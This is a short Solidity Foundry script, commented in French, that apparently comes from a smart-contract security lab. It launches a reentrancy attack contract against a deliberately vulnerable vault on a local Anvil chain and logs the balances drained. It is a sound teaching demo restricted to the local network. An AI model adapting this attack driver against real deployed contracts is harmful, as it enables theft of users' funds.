// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Script, console} from "forge-std/Script.sol";
import {VaultVulnerable} from "../src/vulnerable/VaultVulnerable.sol";
import {AttaqueReentrance} from "../src/attacks/AttaqueReentrance.sol";

/// Demonstration en direct sur Anvil. VAULT = adresse affichee par Deploy.s.sol.
/// La meme commande sert pour la version vulnerable et pour la version corrigee.
contract DemoReentrance is Script {
    function run() external {
        require(block.chainid == 31337, "reseau local uniquement");
        address vault = vm.envAddress("VAULT");
        console.log("Coffre avant (wei) :", vault.balance);
        vm.startBroadcast();
        AttaqueReentrance a = new AttaqueReentrance(vault);
        a.attaquer{value: 1 ether}();
        vm.stopBroadcast();
        console.log("Coffre apres (wei) :", vault.balance);
        console.log("Attaquant (wei)    :", address(a).balance);
    }
}
